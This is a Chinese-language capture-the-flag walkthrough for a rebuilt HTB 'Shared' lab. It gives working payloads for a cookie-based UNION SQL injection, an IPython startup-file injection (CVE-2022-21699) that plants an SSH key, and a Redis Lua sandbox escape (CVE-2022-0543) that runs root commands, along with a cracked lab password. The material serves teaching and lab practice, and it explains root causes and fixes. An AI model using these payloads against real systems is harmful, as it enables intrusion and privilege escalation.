# HTB Shared — 官方题解母稿

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 原题与重建边界

Shared 是一台 HTB Linux / Medium 靶机。TryToPwn 将它重建为一个单目标 Debian 11 容器，玩家入口为 `shared.trytopwn.test`，结算服务使用独立的 `checkout.shared.trytopwn.test` 虚拟主机。

原题主要服务与组件：

- Nginx 1.18.0：提供 HTTPS 商店与独立结算站点。
- OpenSSH 8.4p1 Debian 5+deb11u1：提供系统账户访问。
- MariaDB 10.5.15：保存结算数据库。
- IPython 8.0.0：由定期任务以另一个系统账户启动，受到 CVE-2022-21699 影响。
- Redis 6.0.15：只监听 loopback，使用 Debian 打包的 Lua 运行环境，受到 CVE-2022-0543 影响。

本重建保留真实的 MariaDB SQL 注入、受影响版本的 IPython、Debian Redis/Lua 漏洞、账户权限关系、SSH 隧道与 Redis 的 loopback 访问边界。以下内容是明确的重建差异，不应描述成原始 HTB 文件或源码：

- 原题前台在二手题解中被识别为 PrestaShop 1.7，但原始完整源码快照没有独立恢复；当前使用一个功能完整的 PHP 商店前台重建普通浏览、分类、搜索、商品、购物车与测试结算流程。它不是声称逐文件复刻的 PrestaShop 安装。
- 原题 Go ELF 未恢复。当前 `redis_connector_dev` 是一个真实 Go RESP 客户端重建，执行 AUTH 与 INFO；密码仍通过检查实际二进制字符串获得。
- 原题 `/root/c.sh` 文件未恢复。多个公开 pspy 进程记录显示它等待五秒后清理 `/opt/scripts_review/*`；当前按该可观察行为重建，并由 CI 验证。
- 原题 checkout 数据库只观察到 `product` 与 `user` 两张表。当前保留这两张表的原始三列结构；独立的 `storefront` 数据库承载 TTP 补充的商品展示与测试订单。额外的 `checkout.challenge_flag` 表仅用于 TTP Web 阶段 Flag。

## 攻击链概览

```text
Shared Market
  -> checkout.shared.trytopwn.test
  -> custom_cart Cookie UNION SQL injection
  -> Web Flag + james_mason MD5 hash
  -> offline MD5 recovery (Soleil101)
  -> SSH james_mason
  -> IPython 8.0.0 startup execution (CVE-2022-21699)
  -> SSH dan_smith / User Flag
  -> redis_connector_dev binary inspection
  -> Redis credential recovery
  -> SSH local port forward to 127.0.0.1:6379
  -> Debian CVE-2022-0543 (luaopen_os / os.execute)
  -> Root Flag
```

本 Lab 使用三枚不同的教学 Flag：Web、User 与 Root。Web Flag 是 TryToPwn 增加的阶段目标；User 与 Root 对应原题的系统账户与 root 目标。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN web-flag -->
## 第一阶段：购物车 Cookie SQL 注入与 Web Flag

### 先理解正常业务流程

从 `https://shared.trytopwn.test/` 访问商店。正常用户可以浏览商品、筛选分类、搜索、查看商品详情、加入购物车并前往结算。商店与结算页面使用不同的虚拟主机。

将靶机 IP 写入攻击机 hosts 文件：

```text
TARGET_IP shared.trytopwn.test www.shared.trytopwn.test checkout.shared.trytopwn.test
```

商店加入购物车时，会向浏览器设置 `custom_cart` Cookie。Cookie 解码后是 JSON 对象，键为商品货号，值为数量，例如：

```json
{"53GG2EF8":"1"}
```

这个设计意味着结算服务需要读取客户端提交的商品货号，再查询数据库取得商品信息。问题在于，货号被直接拼接进 SQL 字符串，而不是通过参数化查询传递。

### 确认 UNION SQL 注入

在 Burp Repeater 中拦截结算站点请求，保留正常会话 Cookie，只修改 `custom_cart`。先将 JSON 键替换为带单引号的值，再使用 SQL 注释确认查询上下文。逐步增加 UNION 返回列数，可以确认原查询使用三列。

当前实现中的真实查询结构为：

```sql
SELECT id, code, price
FROM product
WHERE code = '<custom_cart key>'
```

查询的第二列会被结算页面渲染，因此可以通过第二列回显查询结果。以下是本地独立验收使用的 Web Flag 查询逻辑：

```sql
' UNION SELECT 1,
  (SELECT flag FROM challenge_flag WHERE name='web'),
  3-- -
```

将该值作为 `custom_cart` JSON 对象的键提交。由于 JSON 键本身需要进行 URL 编码，实际请求中应使用 Burp 的 Cookie 编辑器或 URL 编码后的 Cookie 值。结算页面第二列会显示完整 Web Flag。

### 枚举原题 checkout 数据库

原题 checkout 数据库只有两张业务表：

| 表 | 字段 |
|---|---|
| `product` | `id`, `code`, `price` |
| `user` | `id`, `username`, `password` |

可以使用同样的三列 UNION 查询读取用户记录：

```sql
' UNION SELECT 1,
  (SELECT CONCAT(username,':',password) FROM user WHERE id=1),
  3-- -
```

返回值中包含：

- Username：`james_mason`
- Password hash：`fc895d4eddc2fc12f995e18c865cf273`

这是 MD5 哈希。将其保存到文件后进行离线恢复。原题公开题解使用 CrackStation；也可以在本地使用 Hashcat 的 MD5 模式与合适字典验证。

恢复结果为 `Soleil101`。该密码与 SSH 账户密码复用，下一阶段可以通过 SSH 建立初始系统访问。

### 这一阶段的安全原因

这里不是 SQL 模拟器，也不是按特定 Payload 返回预设内容。攻击输入进入真实 MariaDB 查询，数据库解析并执行 UNION 查询，第二列的实际查询结果再由 PHP 结算页面渲染。修复方式是使用预处理语句绑定商品货号，并且不要把客户端 Cookie 当成可信的 SQL 片段。
<!-- TTP-WRITEUP:STAGE:END web-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 第二阶段：IPython Startup Injection 与 User Flag

### 从数据库凭据进入 SSH

使用恢复出的密码登录初始账户：

```sh
ssh james_mason@shared.trytopwn.test
```

检查账户与组关系：

```sh
id
```

`james_mason` 属于 `developer` 组。该组对 `/opt/scripts_review` 目录具有写权限。此时应继续检查定期任务，而不是仅凭目录名称推断用途。

### 观察定期任务

使用进程观察工具可以看到，每分钟有任务以 `dan_smith` 身份切换到 `/opt/scripts_review` 并启动 IPython：

```sh
/usr/bin/pkill ipython
cd /opt/scripts_review
/usr/local/bin/ipython
```

确认版本：

```sh
/usr/local/bin/ipython -V
```

目标版本为 IPython 8.0.0。CVE-2022-21699 涉及 IPython 在当前工作目录中查找并执行 profile startup 文件的行为。攻击者若能控制被害用户启动 IPython 时使用的工作目录，就可能在对方账户上下文中执行 startup 代码。

### 利用 startup 目录

IPython 会从当前工作目录下的 `profile_default/startup` 读取启动脚本。由于初始账户对 `/opt/scripts_review` 有写权限，可以建立对应目录并写入 Python 文件：

```sh
cd /opt/scripts_review
mkdir -p profile_default/startup
chmod -R 777 profile_default
```

在 `profile_default/startup` 中放置一段 Python 脚本，使其为 `dan_smith` 写入攻击者提供的 SSH 公钥：

```python
import os

os.makedirs("/home/dan_smith/.ssh", mode=0o700, exist_ok=True)
os.chmod("/home/dan_smith/.ssh", 0o700)

with open("/home/dan_smith/.ssh/authorized_keys", "a") as handle:
    handle.write("ATTACKER_PUBLIC_KEY\n")

os.chmod("/home/dan_smith/.ssh/authorized_keys", 0o600)
```

这里的关键不是获得了一个 IPython shell，而是启动脚本由定期任务以 `dan_smith` 身份执行。脚本修改的是该账户自己的 `authorized_keys`，随后攻击者即可通过 SSH 登录该账户。

### 理解五秒清理窗口

公开进程记录还显示，root 每分钟运行 `/root/c.sh`。观察到的行为是先等待五秒，然后清理 `/opt/scripts_review/*`。原始脚本文件没有恢复，因此当前 Lab 按可观察到的行为重建，而不是声称拿到了原始脚本。

这个时间关系很重要：

1. 在上一次清理结束后写入 startup 文件。
2. 等待下一次每分钟执行的 IPython 任务。
3. IPython 读取并执行 startup 文件。
4. root 清理任务等待五秒后删除注入文件。

清理只删除审阅目录中的注入文件，不会撤销已经写入 `dan_smith/.ssh/authorized_keys` 的公钥。

### 取得 User Flag

使用公钥登录：

```sh
ssh -i attacker_key dan_smith@shared.trytopwn.test
id
cat /home/dan_smith/user.txt
```

确认身份为 `dan_smith` 后，读取 User Flag。至此已跨越初始账户与定期任务账户之间的执行权限边界。
<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 第三阶段：Redis Go Helper、SSH Tunnel 与 CVE-2022-0543

### 检查 sysadmin 组权限

在 `dan_smith` 会话中检查身份：

```sh
id
```

该账户属于 `sysadmin` 组。枚举该组拥有的文件，可以发现：

```text
/usr/local/bin/redis_connector_dev
```

运行该程序会输出 Redis INFO 信息，其中包含 Redis 版本。当前重建使用 Redis 6.0.15。

### 从 Go Helper 恢复 Redis 凭据

运行程序：

```sh
/usr/local/bin/redis_connector_dev
```

它会连接本机 Redis，执行 AUTH 后请求 INFO。由于原始 Go ELF 没有恢复，当前实现是一个真实的 Go RESP 客户端重建，但保留了原题观察到的 AUTH → INFO 行为。将二进制复制到攻击机并检查字符串，可以恢复其内嵌的 Redis 密码：

```sh
strings redis_connector_dev
```

### Redis 只监听 loopback

Redis 只绑定在 `127.0.0.1:6379`，不能从攻击机直接连接。通过 SSH 本地端口转发将目标 loopback Redis 映射到攻击机本地端口：

```sh
ssh -L 16379:127.0.0.1:6379 -i attacker_key \
  dan_smith@shared.trytopwn.test
```

另开一个终端连接转发端口并认证：

```sh
redis-cli -h 127.0.0.1 -p 16379
AUTH REDIS_PASSWORD
INFO server
```

这一步保留了原题的网络边界：Redis 没有对外开放，玩家必须先取得 SSH 访问，再通过隧道访问本机服务。

### Debian CVE-2022-0543

Debian 将 Lua 作为动态库提供给 Redis。受影响的 Redis Lua 沙箱环境没有正确清理 `package` 接口，因此 Lua 脚本可以通过 `package.loadlib` 加载系统 Lua 共享库中的模块。

原题的主要 PoC 使用 `luaopen_os` 加载 OS 模块，再调用 `os.execute` 执行系统命令。Debian 目标上的共享库路径为：

```text
/usr/lib/x86_64-linux-gnu/liblua5.1.so.0
```

在 Redis CLI 中执行一个无害的身份确认命令：

```redis
EVAL 'local os_l = package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0", "luaopen_os"); local os = os_l(); os.execute("id -u > /dev/shm/redis_uid"); return 0' 0
```

随后从 SSH 会话读取结果：

```sh
cat /dev/shm/redis_uid
```

结果为 `0`，证明命令在 Redis 进程的 Root 身份下执行。当前 Lab 也保留了公开 PoC 中的 `luaopen_io/io.popen` 方式，以便通过 Redis 响应直接取得命令输出；两种方式都由独立 E2E 验证。

### 读取 Root Flag

使用同一漏洞边界将 Root Flag 写入可由 `dan_smith` 读取的临时文件：

```redis
EVAL 'local os_l = package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0", "luaopen_os"); local os = os_l(); os.execute("cat /root/root.txt > /dev/shm/shared_root_flag"); return 0' 0
```

回到 SSH 会话：

```sh
cat /dev/shm/shared_root_flag
```

这一步证明 Redis 进程的 Root 身份可以读取 `/root/root.txt`。在 TryToPwn 的隔离容器中，这只是容器内 Root，不会获得 Docker 宿主机权限。

### 漏洞根因与修复

CVE-2022-0543 的根因是 Debian/Ubuntu 对 Redis Lua 的动态库打包方式与沙箱初始化之间的缺陷。修复应使用已修复的发行版 Redis 软件包，并确保 Lua 沙箱不暴露可用于加载任意系统库的 `package.loadlib` 接口。仅仅给 Redis 增加密码并不能修复这个漏洞；密码只限制未认证访问者，无法保护已经取得 Redis 凭据的攻击者。
<!-- TTP-WRITEUP:STAGE:END root-flag -->

## 复现证据与资源

- 最新完整验收：[GitHub Actions #47570805526](https://github.com/10010100111000/AttackBoxModule/actions/runs/47570805526)。
- 四组验收覆盖普通商店流程、三列 Cookie SQLi、IPython 跨用户执行与五秒清理、Redis 隧道及两种 Lua 模块加载方式。
- 镜像大小：150,633,060 bytes，约 143.6 MiB。
- 运行内存：83.66 MiB；进程数：37。
- MariaDB：10.5.15；Redis：6.0.15；IPython：8.0.0。

## 参考资料

- [HTB Shared — 0xdf](https://0xdf.gitlab.io/2022/11/12/htb-shared.html)
- [HTB Shared — 0xPThree](https://github.com/0xPThree/0xpthree.github.io/blob/915bcf2c08f079694e2eff56e1b0fc9d4dbe75eb/posts/2022-08-25-htb-writeup-shared/2022-08-25-htb-writeup-shared.qmd)
- [HTB Shared — 7Rocky](https://7rocky.github.io/en/htb/shared/)
- [IPython CVE-2022-21699 Advisory](https://github.com/advisories/GHSA-pq7m-3gw7-gq5x)
- [Debian CVE-2022-0543 Tracker](https://security-tracker.debian.org/tracker/CVE-2022-0543)
- [Rapid7 — CVE-2022-0543 Analysis](https://www.rapid7.com/blog/post/2022/02/18/redis-cve-2022-0543-analysis/)
